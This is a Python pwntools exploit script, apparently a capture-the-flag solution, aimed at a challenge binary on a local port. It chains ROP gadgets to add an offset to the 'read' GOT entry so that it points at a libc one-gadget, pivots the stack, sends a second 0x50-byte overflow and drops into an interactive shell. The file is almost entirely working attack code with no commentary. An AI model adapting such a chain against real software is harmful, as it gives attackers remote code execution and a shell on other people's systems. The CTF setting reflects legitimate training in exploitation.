import time
from pathlib import Path

from pwn import ELF, context, p64, remote

sleep = time.sleep

DISTRIB = Path(__file__).resolve().parent.parent / "distrib"

elf = ELF(str(DISTRIB / "main"))
libc = ELF(str(DISTRIB / "libc.so.6"))

context.terminal = ["tmux", "splitw", "-h"]
context.log_level = "debug"
context.binary = elf

p = remote("127.0.0.1", 22004)
# gdb.attach(p, gdbscript='c')

POP_RBX = 0x000000000040112A
POP_RBP = 0x000000000040110D
LEAVE = 0x000000000040115E
ADD_GADGET = 0x000000000040110C
ADD_RSP = 0x0000000000401012
POP_RSP = 0x000000000040112C

offset = libc.sym["read"]
one_gadgets = [0x583EC, 0x583F3, 0xEF4CE, 0xEF527, 0xEF52B, 0x11195A]

payload = p64(0)
payload += p64(POP_RBX) + p64(one_gadgets[-3] - offset, signed=True)
payload += p64(ADD_GADGET)
payload += p64(POP_RBP) + p64(0x403F00)
payload += p64(POP_RSP) + p64(elf.got["read"])

p.send(payload)
sleep(0.1)

payload = b"A" * 0x50
payload += p64(elf.got["read"] + 0x3D)
payload += p64(ADD_RSP)
input("[!] second payload")
p.send(payload)
sleep(0.1)

p.interactive()
